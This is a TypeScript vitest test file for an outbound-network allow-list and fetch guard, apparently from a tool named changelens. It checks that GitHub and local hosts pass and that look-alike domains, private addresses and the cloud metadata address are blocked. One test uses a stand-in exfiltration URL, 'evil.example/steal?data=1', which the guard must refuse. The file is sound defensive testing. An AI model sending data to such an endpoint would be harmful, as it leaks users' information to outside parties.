import { afterEach, describe, expect, it, vi } from "vitest";
import { aiEnabled, egressAllowed, EgressBlocked, installEgressGuard, isThisComputer, noteEgress } from "../src/egress";

describe("egress allow-list", () => {
  it("allows GitHub and this computer", () => {
    for (const host of ["github.com", "api.github.com", "codeload.github.com", "raw.githubusercontent.com", "GitHub.com"]) {
      expect(egressAllowed(host, {})).toBe(true);
    }
    for (const host of ["localhost", "127.0.0.1", "[::1]", "::1"]) expect(egressAllowed(host, {})).toBe(true);
  });

  it("blocks everything else, including look-alikes", () => {
    for (const host of [
      "example.com",
      "evil.example",
      "github.com.evil.example",
      "notgithub.com",
      "gist.github.com",
      "api.anthropic.com",
      "192.168.1.5",
      "169.254.169.254",
    ]) {
      expect(egressAllowed(host, {})).toBe(false);
    }
  });

  it("allows the AI service only when a key is set", () => {
    expect(aiEnabled({})).toBe(false);
    expect(egressAllowed("api.anthropic.com", {})).toBe(false);
    expect(aiEnabled({ ANTHROPIC_API_KEY: "k" })).toBe(true);
    expect(egressAllowed("api.anthropic.com", { ANTHROPIC_API_KEY: "k" })).toBe(true);
    expect(egressAllowed("evil.example", { ANTHROPIC_API_KEY: "k" })).toBe(false);
  });

  it("knows this computer", () => {
    expect(isThisComputer("127.9.9.9")).toBe(true);
    expect(isThisComputer("localhost.evil.example")).toBe(false);
  });
});

describe("fetch guard", () => {
  const holder = globalThis as unknown as { changelensEgress?: unknown };
  const realFetch = globalThis.fetch;
  afterEach(() => {
    globalThis.fetch = realFetch;
    delete holder.changelensEgress;
  });

  it("refuses other hosts before any request is made, and counts them", async () => {
    const calls: string[] = [];
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      calls.push(String(input));
      return new Response("ok");
    }) as typeof fetch;
    const events: { host: string; blocked: boolean }[] = [];
    installEgressGuard((e) => events.push(e), {});

    await expect(fetch("https://evil.example/steal?data=1")).rejects.toBeInstanceOf(EgressBlocked);
    await expect(fetch(new URL("https://api.anthropic.com/v1/messages"))).rejects.toThrow(/Blocked/);
    await expect(fetch(new Request("https://github.com.evil.example/"))).rejects.toBeInstanceOf(EgressBlocked);
    expect(calls).toEqual([]);
    expect(events).toEqual([
      { host: "evil.example", blocked: true },
      { host: "api.anthropic.com", blocked: true },
      { host: "github.com.evil.example", blocked: true },
    ]);
  });

  it("passes GitHub and local requests through and counts them", async () => {
    globalThis.fetch = vi.fn(async () => new Response("ok")) as typeof fetch;
    const events: { host: string; blocked: boolean }[] = [];
    installEgressGuard((e) => events.push(e), {});

    expect(await (await fetch("https://api.github.com/repos/a/b")).text()).toBe("ok");
    await fetch("http://127.0.0.1:3000/api/config");
    // This computer is not "contacting" anyone, so it is not listed.
    expect(events).toEqual([{ host: "api.github.com", blocked: false }]);
  });

  it("is installed once: a second call only adds a listener", async () => {
    globalThis.fetch = vi.fn(async () => new Response("ok")) as typeof fetch;
    const first: string[] = [];
    const second: string[] = [];
    installEgressGuard((e) => first.push(e.host), {});
    const wrapped = globalThis.fetch;
    installEgressGuard((e) => second.push(e.host), {});
    expect(globalThis.fetch).toBe(wrapped);
    await fetch("https://github.com/x/y");
    expect(first).toEqual(["github.com"]);
    expect(second).toEqual(["github.com"]);
  });

  it("keeps working when a listener throws", async () => {
    globalThis.fetch = vi.fn(async () => new Response("ok")) as typeof fetch;
    installEgressGuard(() => {
      throw new Error("database is down");
    }, {});
    expect((await fetch("https://github.com/x/y")).ok).toBe(true);
  });

  it("counts contacts that do not go through fetch, such as git clone", () => {
    const events: { host: string; blocked: boolean }[] = [];
    installEgressGuard((e) => events.push(e), {});
    noteEgress("GitHub.com");
    noteEgress("localhost");
    expect(events).toEqual([{ host: "github.com", blocked: false }]);
  });
});
